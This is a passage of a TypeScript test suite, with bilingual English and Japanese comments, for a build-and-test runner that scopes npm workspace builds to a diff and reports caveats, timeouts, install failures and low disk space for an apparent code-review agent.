      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.build).toEqual([]);
    expect(rep.test).toEqual([]);
    expect(rep.ok).toBe(true);
    expect(rep.testScope?.caveat).toContain('scripts/build.js');
    expect(rep.note).toContain('caveat');
    expect(rep.note).not.toContain('complete answer');

    // The merge-base probe (build-only) over the same diff reports no
    // testScope and no inert-prose label — it is a probe, not a verdict.
    //
    // 日本語
    // 同じ差分に対するマージベースのプローブ（build-only）は testScope も「無害な文章」ラベルも報告しない —
    // それはプローブであって判定ではない。
    const probe = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      buildOnly: true,
      exec: okExec,
    });
    expect(probe.testScope).toBeUndefined();
    expect(probe.note).toContain('build-only probe');
    expect(probe.note).not.toContain('inert prose');
  });

  // 【補足】スコープ内のどのワークスペースにもテストスクリプトが無ければ「テストは実行されなかった」と注記すること。
  it('says no tests ran when no workspace in scope defines a test script', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0' },
    });
    pkg('packages/b', { name: '@x/b', scripts: { test: 'exit 0' } });
    pkg('packages/c', { name: '@x/c', scripts: { test: 'exit 0' } });
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.build.map((b) => b.command)).toEqual([
      'npm run build --workspace="packages/core"',
    ]);
    expect(rep.test).toEqual([]);
    expect(rep.ok).toBe(true);
    expect(rep.note).toContain('no workspace in scope defines a test script');
  });

  it('records a caveat — and still runs the closure — when it covers more than half the workspaces', () => {
    // With core feeding both dependents, the closure is 3 of the 5 testable
    // suites (the root defines a test too, and it counts in the total) — past
    // half, so the report says the scoped set is not a meaningful narrowing.
    // The closure still runs: the root's full suite cannot finish inside a
    // command deadline on a large monorepo, so a full-suite fallback would
    // only ever report a timeout.
    //
    // 日本語
    // core が両方の依存元に供給しているので、クロージャはテスト可能な 5 スイート中 3 つ（ルートもテストを
    // 定義しており、合計に数える）— 半分を超えるので、レポートは「範囲付きの集合が意味のある絞り込みではない」と述べる。
    // それでもクロージャは実行する: 大きなモノレポではルートのフルスイートはコマンド期限内に終わらないので、
    // フルスイートへのフォールバックはタイムアウトを報告するだけになってしまう。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/a', {
      name: '@x/a',
      dependencies: { '@x/core': '*' },
      scripts: { test: 'exit 0' },
    });
    pkg('packages/b', {
      name: '@x/b',
      dependencies: { '@x/core': '*' },
      scripts: { test: 'exit 0' },
    });
    pkg('packages/island', { name: '@x/island', scripts: { test: 'exit 0' } });
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope?.caveat).toContain(
      '3 of 5 testable suites (including the root)',
    );
    expect(rep.testScope?.caveat).toContain('more than half');
    // The closure runs, suite by suite — never the root's full-suite command.
    // Affected (core) first, dependents after.
    //
    // 日本語
    // クロージャはスイートごとに実行される — ルートのフルスイートのコマンドは決して使わない。
    // 影響を受けた core が先、依存元が後。
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
      'npm test --workspace="packages/a"',
      'npm test --workspace="packages/b"',
    ]);
    // The BUILD stays scoped too: packages outside the closure cannot have
    // been broken at compile time.
    //
    // 日本語
    // ビルドも範囲付きのまま: クロージャ外のパッケージがコンパイル時に壊れることはあり得ない。
    expect(rep.buildSet).not.toContain('packages/island');
    expect(rep.note).toContain('Caveat:');
    expect(rep.ok).toBe(true);
  });

  // 【補足】差分がワークスペース外のファイルにも触れる場合、範囲付きスイートを実行しつつ注意書きを記録すること。
  it('runs the scoped suites and records a caveat when the diff also touches non-workspace files', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/b', { name: '@x/b', scripts: { test: 'exit 0' } });
    pkg('packages/c', { name: '@x/c', scripts: { test: 'exit 0' } });
    writePlan(['packages/a/src/x.ts', 'scripts/build.js']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope?.caveat).toContain('scripts/build.js');
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/a"',
    ]);
    // The workspace part of the diff still gets its scoped compile signal.
    // 差分のワークスペース部分は、引き続き範囲付きのコンパイル結果（シグナル）を得る。
    expect(rep.affected).toEqual(['packages/a']);
    expect(rep.build.map((b) => b.command)).toEqual([
      'npm run build --workspace="packages/a"',
    ]);
  });

  it('does not widen an outside-file caveat to every workspace — the closure still runs', () => {
    // eslint.config.js is influential, but the run stays the diff's closure:
    // b does not depend on a, so its suite cannot fail from this diff.
    //
    // 日本語
    // eslint.config.js は影響力があるが、実行は差分のクロージャのまま: b は a に依存しないので、
    // そのスイートがこの差分で失敗することはあり得ない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/b', { name: '@x/b', scripts: { test: 'exit 0' } });
    writePlan(['packages/a/src/x.ts', 'eslint.config.js']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope?.caveat).toContain('eslint.config.js');
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/a"',
    ]);
  });

  it('records a caveat when a workspace package.json does not parse, and runs the visible closure', () => {
    // An unparseable manifest means the dependency graph is missing that
    // package's reverse edges — a dependent of the diff could be invisible.
    // The visible closure still runs; the caveat discloses the gap.
    //
    // 日本語
    // パースできないマニフェストは、依存グラフからそのパッケージの逆向きの辺が欠けていることを意味する —
    // 差分の依存元が見えなくなっているかもしれない。見えているクロージャは実行し、注意書きでその欠落を開示する。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/b', { name: '@x/b', scripts: { test: 'exit 0' } });
    pkg('packages/c', { name: '@x/c', scripts: { test: 'exit 0' } });
    mkdirSync(join(root, 'packages', 'broken'), { recursive: true });
    writeFileSync(
      join(root, 'packages', 'broken', 'package.json'),
      '{ not json',
    );
    writePlan(['packages/a/src/x.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope?.caveat).toContain('packages/broken');
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/a"',
    ]);
  });

  it('records a caveat when a workspace manifest parses but has no usable name', () => {
    // npm links a nameless member and its dependencies all the same, so its
    // missing reverse edges are the same gap as an unparseable manifest.
    //
    // 日本語
    // npm は名前の無いメンバーとその依存もそのままリンクするので、その逆向きの辺の欠落は、
    // パースできないマニフェストと同じ欠落である。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/nameless', {
      dependencies: { '@x/core': '*' },
      scripts: { test: 'exit 0' },
    });
    pkg('packages/b', { name: '@x/b', scripts: { test: 'exit 0' } });
    pkg('packages/c', { name: '@x/c', scripts: { test: 'exit 0' } });
    writePlan(['packages/core/src/x.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope?.caveat).toContain('packages/nameless');
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/core"',
    ]);
  });

  it('discloses a diff inside a negated member — softly, never as an incomplete scope', () => {
    // packages/desktop is a separate toolchain (its own lockfile); a diff
    // inside it cannot fail any npm workspace's suite, so "nothing to run"
    // stays the answer — disclosed softly (its own suite did not run), never
    // as an incomplete scope.
    //
    // 日本語
    // packages/desktop は別のツールチェーン（独自のロックファイル）である。その中の差分はどの npm ワークスペースの
    // スイートも失敗させ得ないので、「実行するものは無い」が答えのまま — 控えめに開示し（そのパッケージ自身の
    // スイートは実行されなかった）、決して不完全なスコープとしては扱わない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*', '!packages/desktop'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/desktop', {
      name: '@x/desktop',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/desktop/src/main.rs']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.build).toEqual([]);
    expect(rep.test).toEqual([]);
    expect(rep.testScope?.workspaces).toEqual([]);
    expect(rep.testScope?.caveat).toContain('packages/desktop/src/main.rs');
    expect(rep.testScope?.caveat).toContain('were not run');
    expect(rep.note).toContain('were not run');
  });

  it('keeps a plain single-package repo report free of the testScope field', () => {
    // A single-package repo's one suite IS its full suite — the field would
    // claim a scoping decision that never happened, and this repo shape's
    // report must stay byte-identical to what it was before scoping existed.
    //
    // 日本語
    // 単一パッケージのリポジトリのスイートは 1 つで、それがフルスイートそのもの — このフィールドは起きていない
    // スコープ決定を主張することになり、このリポジトリ形状のレポートはスコープ機能が存在する前とバイト単位で
    // 同一でなければならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'solo',
        scripts: { build: 'exit 0', test: 'exit 0' },
      }),
    );
    writePlan(['src/index.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.ok).toBe(true);
    expect(JSON.stringify(rep)).not.toContain('testScope');
  });

  // 【補足】ビルド失敗時は出力を含めて報告し、ok を false にし、「Correlate（差分と突き合わせよ）」と注記すること。
  it('reports a build failure with its output, and does not call it ok', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 1' } });
    writePlan(['packages/a/src/x.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => ({
        command,
        exitCode: 1,
        seconds: 1,
        timedOut: false,
        output: 'src/x.ts(1,1): error TS2345: nope',
      }),
    });
    expect(rep.ok).toBe(false);
    expect(rep.build.at(-1)?.exitCode).toBe(1);
    expect(rep.build.at(-1)?.output).toContain('TS2345');
    expect(rep.note).toContain('Correlate');
    // The run never reached its test phase, so it must not carry a scope that
    // would read as "the suites ran" in the agent's brief.
    //
    // 日本語
    // 実行はテストフェーズに到達していないので、エージェントの brief で「スイートが実行された」と読まれる
    // スコープを持ってはならない。
    expect(rep.testScope).toBeUndefined();
  });

  // 【補足】widening（ビルド集合の拡張）の中心的なテスト: コンパイラが名指しした未宣言の依存パッケージを
  // ビルド集合に加えて再ビルドし、最初の失敗をレポートに残さないこと。
  it('widens on a compiler-named workspace package, and leaves no false failure behind', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    // `leaf` needs `@x/templates` at compile time but declares no dependency on it
    // — exactly what a tsconfig `paths` entry into another package's sources does.
    // It fails until `templates` has been built.
    //
    // 日本語
    // `leaf` はコンパイル時に `@x/templates` を必要とするが、それへの依存を宣言していない — 他パッケージの
    // ソースへの tsconfig の `paths` エントリがまさにそうなる。`templates` がビルドされるまで失敗する。
    pkg('packages/templates', {
      name: '@x/templates',
      scripts: { build: 'exit 0' },
    });
    pkg('packages/leaf', {
      name: '@x/leaf',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/leaf/src/x.ts']);

    let templatesBuilt = false;
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        const ws = wsOf(command);
        if (
          command.startsWith('npm run build') &&
          ws === 'packages/templates'
        ) {
          templatesBuilt = true;
          return {
            command,
            exitCode: 0,
            seconds: 1,
            timedOut: false,
            output: '',
          };
        }
        if (
          command.startsWith('npm run build') &&
          ws === 'packages/leaf' &&
          !templatesBuilt
        ) {
          return {
            command,
            exitCode: 2,
            seconds: 1,
            timedOut: false,
            output: "error TS2307: Cannot find module '@x/templates'",
          };
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    expect(rep.widenedWith).toEqual(['@x/templates']);
    // Ordered first: no declared edge can place it, so the topological sort would
    // otherwise fall back on the alphabet and rebuild the same failure.
    //
    // 日本語
    // 先頭に並ぶ: 宣言された辺ではそれを配置できないので、そうしないとトポロジカルソートはアルファベット順に
    // フォールバックし、同じ失敗を再現してしまう。
    expect(rep.buildSet[0]).toBe('packages/templates');
    expect(rep.ok).toBe(true);

    // The regression this pins: the failed FIRST attempt must not survive in the
    // report. An agent told "a build failure in a changed file is a Critical" would
    // read it and file a public blocker on a PR whose build passes.
    //
    // 日本語
    // これが固定する回帰: 失敗した「最初の」試行がレポートに残ってはならない。「変更ファイルのビルド失敗は
    // Critical だ」と教えられたエージェントはそれを読み、ビルドが通っている PR に公開のブロッカーを登録してしまう。
    expect(rep.build.filter((r) => r.exitCode !== 0)).toEqual([]);
  });

  it('stops widening at the attempt cap when the compiler keeps naming new packages', () => {
    // The loop is bounded at `attempt <= 3` (four tries). A build that names a fresh
    // missing workspace package on every attempt must exhaust the cap and report a
    // failure, not spin. Uses the exec seam so it is deterministic and shell-free.
    //
    // 日本語
    // ループは `attempt <= 3`（4 回試行）で上限がある。試行のたびに新しい欠落ワークスペースパッケージを名指しする
    // ビルドは、上限を使い切って失敗を報告しなければならず、空回りしてはならない。exec の差し替え口を使うので
    // 決定的でシェルを使わない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    for (const p of ['leaf', 'p1', 'p2', 'p3', 'p4']) {
      pkg(`packages/${p}`, {
        name: `@x/${p}`,
        scripts: { build: 'x', test: 'x' },
      });
    }
    writePlan(['packages/leaf/src/x.ts']);

    // Each build attempt fails naming the *next* package, forever.
    // 各ビルド試行は「次の」パッケージを名指しして失敗し、それが永遠に続く。
    const order = ['@x/p1', '@x/p2', '@x/p3', '@x/p4', '@x/p5'];
    let builds = 0;
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        if (command.startsWith('npm run build')) {
          const name = order[Math.min(builds++, order.length - 1)];
          return {
            command,
            exitCode: 2,
            seconds: 1,
            timedOut: false,
            output: `error TS2307: Cannot find module '${name}'`,
          };
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    // Four attempts (0..3), then it stops rather than spinning. (rep.build holds
    // only the last failure — the intermediate ones are filtered on each widen — so
    // the exec counter is what proves the loop is bounded.)
    //
    // 日本語
    // 4 回の試行（0..3）の後、空回りせずに止まる。（rep.build は最後の失敗しか持たない — 途中のものは widen の
    // たびにフィルタされる — ので、ループが有界であることを証明するのは exec のカウンターである。）
    expect(builds).toBe(4);
    expect(rep.ok).toBe(false);
    // Exactly three widenings (attempts 0-2 each add one package; attempt 3 is
    // terminal) — a tight bound catches an over-widening regression the loose one
    // would miss.
    //
    // 日本語
    // widening はちょうど 3 回（試行 0〜2 がそれぞれ 1 パッケージを加え、試行 3 が終端）—
    // 厳密な上限は、緩い上限では見逃す過剰 widening の回帰を捕まえる。
    expect(rep.widenedWith.length).toBe(3);
    expect(rep.note).toContain('Correlate');
    // The exhaustion branch returns before the test loop, so no test ran.
    // 上限到達の分岐はテストループの前に return するので、テストは実行されていない。
    expect(rep.test).toEqual([]);
  });

  it('does not widen — or re-time-out — when a build TIMES OUT mid-widening', () => {
    // A timeout leaves partial output that can contain a `Cannot find module` line.
    // That must not be read as a too-small build set and retried under another full
    // deadline; a timeout is infrastructure, so it aborts at once.
    //
    // 日本語
    // タイムアウトは `Cannot find module` 行を含み得る途中までの出力を残す。それを「ビルド集合が小さすぎる」と
    // 読んで、もう一度フル期限で再試行してはならない。タイムアウトはインフラ要因なので、即座に中止する。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/shared-ui', {
      name: '@x/shared-ui',
      scripts: { build: 'x' },
    });
    pkg('packages/leaf', {
      name: '@x/leaf',
      scripts: { build: 'x', test: 'x' },
    });
    writePlan(['packages/leaf/src/x.ts']);

    const builds: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        if (command.startsWith('npm run build')) {
          builds.push(command);
          // Times out, and its partial output happens to name a real workspace pkg.
          // タイムアウトし、その途中出力がたまたま実在するワークスペースパッケージを名指ししている。
          return {
            command,
            exitCode: null,
            seconds: 60,
            timedOut: true,
            output: "error TS2307: Cannot find module '@x/shared-ui'",
          };
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    expect(rep.widenedWith).toEqual([]); // did not treat the timeout as a graph gap （タイムアウトをグラフの欠落として扱わなかった）
    expect(builds.length).toBe(1); // aborted after the first, did not retry （最初の 1 回で中止し、再試行しなかった）
    expect(rep.ok).toBe(false);
    expect(rep.note).toContain('infrastructure');
    expect(rep.note).not.toContain('Critical');
  });

  it('excludes a negated workspace from the build set (integration)', () => {
    // `!packages/excluded` must keep that package out — building it could fail on a
    // repo where it is a separate toolchain (e.g. packages/desktop, its own lockfile).
    //
    // 日本語
    // `!packages/excluded` はそのパッケージを除外し続けなければならない — 別のツールチェーンである
    // リポジトリ（例: 独自のロックファイルを持つ packages/desktop）では、それをビルドすると失敗し得る。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*', '!packages/excluded'],
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/excluded', {
      name: '@x/excluded',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 1' },
    });
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    // core changed; excluded depends on it but is negated out, so it is not built.
    // core が変更された。excluded は core に依存するが否定パターンで除外されているので、ビルドされない。
    expect(rep.buildSet).toContain('packages/core');
    expect(rep.buildSet).not.toContain('packages/excluded');
    expect(rep.ok).toBe(true);
  });

  // 【補足】プランファイルが存在しない・JSON オブジェクトでない場合に、スタックトレースではなく説明的なエラーを投げること。
  it('throws a descriptive error for a missing plan file', () => {
    expect(() =>
      runBuildTest({
        plan: join(root, 'does-not-exist.json'),
        worktree: root,
        timeout: 5,
        install: false,
      }),
    ).toThrow(/cannot read the plan/);
  });

  it('throws a descriptive error for a plan that is valid JSON but not an object', () => {
    const bad = join(root, 'bad.json');
    writeFileSync(bad, 'null');
    expect(() =>
      runBuildTest({ plan: bad, worktree: root, timeout: 5, install: false }),
    ).toThrow(/not a JSON object/);
    writeFileSync(bad, '[1,2,3]');
    expect(() =>
      runBuildTest({ plan: bad, worktree: root, timeout: 5, install: false }),
    ).toThrow(/not a JSON object/);
  });

  it('carries on when the install exits non-zero but leaves a usable tree', () => {
    // The live failure this pins. `npm ci` runs the project's `prepare` script, and
    // this repo's runs `npm run build` + `npm run bundle` over the WHOLE monorepo.
    // On the PR under review that build hit a pre-existing type error in a package
    // the diff does not touch. `npm ci` exited 1. build-test gave up having built
    // and tested nothing — withholding the one deterministic signal a review has,
    // because an unrelated package failed to compile during an install.
    //
    // The packages WERE installed; `node_modules` was on disk (8.8 MB of it). The
    // exit code was never the right question.
    //
    // 日本語
    // これが固定する実際の失敗。`npm ci` はプロジェクトの `prepare` スクリプトを実行し、このリポジトリのそれは
    // モノレポ「全体」に対して `npm run build` + `npm run bundle` を実行する。レビュー対象の PR では、そのビルドが
    // 差分の触れていないパッケージの既存の型エラーに当たった。`npm ci` は 1 で終了した。build-test は何もビルドも
    // テストもせずに諦めた — インストール中に無関係なパッケージがコンパイルに失敗したせいで、レビューが持つ唯一の
    // 決定的なシグナルを差し控えてしまった。
    //
    // パッケージはインストールされて「いた」。`node_modules` はディスク上にあった（8.8 MB）。
    // 終了コードはそもそも問うべきことではなかった。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/a/src/x.ts']);
    rmSync(join(root, 'node_modules'), { recursive: true, force: true });

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      // An install that fails the way this repo's does: the tree lands COMPLETE (the
      // `.package-lock.json` marker is written before `prepare` runs), then the
      // building `prepare` script blows up on someone else's file, exit 1.
      //
      // 日本語
      // このリポジトリと同じ失敗の仕方をするインストール: ツリーは「完全に」配置され（`.package-lock.json`
      // マーカーは `prepare` の実行前に書かれる）、その後ビルドを行う `prepare` スクリプトが他人のファイルで
      // 爆発し、終了コード 1 になる。
      exec: (command, cwd, _timeoutMs) => {
        calls.push(command);
        if (command.startsWith('npm ci')) {
          mkdirSync(join(cwd, 'node_modules'), { recursive: true });
          writeFileSync(join(cwd, 'node_modules', '.package-lock.json'), '{}');
          return {
            command,
            exitCode: 1,
            seconds: 190,
            timedOut: false,
            output:
              "client/components/ChatEditor.tsx(21,10): error TS2300: Duplicate identifier 'useWebShellPortalRoot'.",
          };
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    expect(rep.install?.exitCode).toBe(1);
    // It went on to answer the question the review actually came to ask.
    // レビューが本当に知りたかった問いに答えるところまで進んだ。
    expect(calls).toContain('npm run build --workspace="packages/a"');
    expect(calls).toContain('npm test --workspace="packages/a"');
    expect(rep.build.length).toBeGreaterThan(0);
    expect(rep.test.length).toBeGreaterThan(0);
    // And it says what happened, in the terms the agent must report it in.
    // そして何が起きたかを、エージェントが報告すべき言葉で述べる。
    expect(rep.note).toContain('informational');
    expect(rep.note).toContain('never as a Critical');
  });

  // 【補足】インストールが失敗し、しかもツリー（node_modules）が何も残らなかった場合に限って諦めること。
  it('gives up only when the install leaves NO tree behind', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 0' } });
    writePlan(['packages/a/src/x.ts']);
    rmSync(join(root, 'node_modules'), { recursive: true, force: true });

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command) => ({
        command,
        exitCode: 1,
        seconds: 2,
        timedOut: false,
        output: 'ENOENT: no such file or directory, open package-lock.json',
      }),
    });

    expect(rep.ok).toBe(false);
    expect(rep.build).toEqual([]);
    expect(rep.note).toContain('nothing could be built');
  });

  // 【補足】ビルドコマンドのタイムアウトは timedOut に記録され、インフラ要因として注記されること。
  it('records a build-command timeout in timedOut and frames it as infrastructure', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 0' } });
    writePlan(['packages/a/src/x.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => ({
        command,
        exitCode: null,
        seconds: 60,
        timedOut: true,
        output: '',
      }),
    });
    expect(rep.timedOut).toEqual(['npm run build --workspace="packages/a"']);
    expect(rep.ok).toBe(false);
    // The whole point of the field: the agent must not file this as a Critical.
    // このフィールドの存在意義そのもの: エージェントはこれを Critical として登録してはならない。
    expect(rep.note).toContain('infrastructure');
    expect(rep.note).not.toContain('Critical');
  });

  it('aborts when the install times out, rather than building an incomplete tree', () => {
    // A timeout kills `npm ci` mid-download and leaves a PARTIAL node_modules.
    // Building against it produces "module not found" errors that look like defects
    // in the diff and are not. Unlike a `prepare` failure (which leaves a complete
    // tree), a timeout must abort even though node_modules exists.
    //
    // 日本語
    // タイムアウトはダウンロード途中の `npm ci` を kill し、「途中までの」node_modules を残す。それに対して
    // ビルドすると、差分の欠陥のように見えて実はそうではない "module not found" エラーが出る。`prepare` の失敗
    // （完全なツリーを残す）とは違い、タイムアウトは node_modules が存在していても中止しなければならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/a/src/x.ts']);
    rmSync(join(root, 'node_modules'), { recursive: true, force: true });

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command, cwd) => {
        calls.push(command);
        if (command.startsWith('npm ci')) {
          // Timed out mid-download: a partial tree exists, exitCode is null.
          // ダウンロード途中でタイムアウト: 途中までのツリーが存在し、exitCode は null。
          mkdirSync(join(cwd, 'node_modules'), { recursive: true });
          return {
            command,
            exitCode: null,
            seconds: 60,
            timedOut: true,
            output: '',
          };
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    expect(rep.install?.timedOut).toBe(true);
    expect(rep.ok).toBe(false);
    // It must NOT have gone on to build against the half-installed tree.
    // 半分しかインストールされていないツリーに対して、ビルドへ進んでいてはならない。
    expect(calls.some((c) => c.startsWith('npm run build'))).toBe(false);
    expect(rep.note).toContain('infrastructure');
    expect(rep.note).not.toContain('Critical');
  });

  it('skips `npm ci` on a low disk, with the deadline-skip shape and disclosure', () => {
    // The dogfood failure this pins: ~2.7G free, `npm ci` ran 33 seconds, died
    // on ENOSPC, and the now-full disk failed every agent downstream. The
    // preflight finds that out before the command runs, and reports it exactly
    // like a deadline skip: nothing executed, ok:false, and a note that frames
    // the skip as environment — never a finding against the PR.
    //
    // 日本語
    // これが固定するドッグフーディング（dogfood）での失敗: 空き約 2.7G で `npm ci` が 33 秒走り、ENOSPC で死に、
    // 満杯になったディスクが下流のすべてのエージェントを失敗させた。事前チェック（preflight）はコマンド実行前に
    // それを見つけ、期限によるスキップとまったく同じように報告する: 何も実行せず、ok:false、そしてスキップを
    // 環境要因として扱う注記 — 決して PR に対する指摘にはしない。
    // 【補足】statfsSyncMock の戻り値（bavail × bsize = 空きバイト数）を差し替えて低ディスク状態を作る。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/a/src/x.ts']);
    rmSync(join(root, 'node_modules'), { recursive: true, force: true });
    statfsSyncMock.mockReturnValue({ bavail: 2.9e9, bsize: 1 }); // ~2.7G free （空き容量は約 2.7 GB）

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    // Nothing ran: not `npm ci`, and not a build against the absent tree.
    // 何も実行されていない: `npm ci` も、存在しないツリーに対するビルドも。
    expect(calls).toEqual([]);
    expect(rep.install).toBeNull();
    // The same shape a deadline skip leaves: ok:false, empty build/test, and a
    // note the agent reports as informational. (`timedOut` stays empty — no
    // command ran long enough to time out.)
    //
    // 日本語
    // 期限によるスキップが残すのと同じ形: ok:false、build/test は空、そしてエージェントが情報として
    // 報告する注記。（`timedOut` は空のまま — タイムアウトするほど長く実行されたコマンドは無い。）
    expect(rep.ok).toBe(false);
    expect(rep.build).toEqual([]);
    expect(rep.test).toEqual([]);
    expect(rep.timedOut).toEqual([]);
    expect(rep.note).toContain('Insufficient disk space (2.7G free');
    expect(rep.note).toContain('skipped `npm ci --no-audit --no-fund`');
    expect(rep.note).toContain('environment');
    expect(rep.note).toContain('informational');
    expect(rep.note).not.toContain('Critical');
  });

  it('skips the build phase when a warm tree meets a nearly-full disk', () => {
    // A complete node_modules skips the install (and its 3 GiB gate) entirely,
    // but a compile that hits ENOSPC mid-write fails with errors that read as
    // defects in the diff — and leaves the disk full for every later agent.
    //
    // 日本語
    // 完全な node_modules はインストール（とその 3 GiB のゲート）を丸ごとスキップするが、書き込み途中で
    // ENOSPC に当たったコンパイルは差分の欠陥のように読めるエラーで失敗し — 後続のすべてのエージェントのために
    // ディスクを満杯のまま残してしまう。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
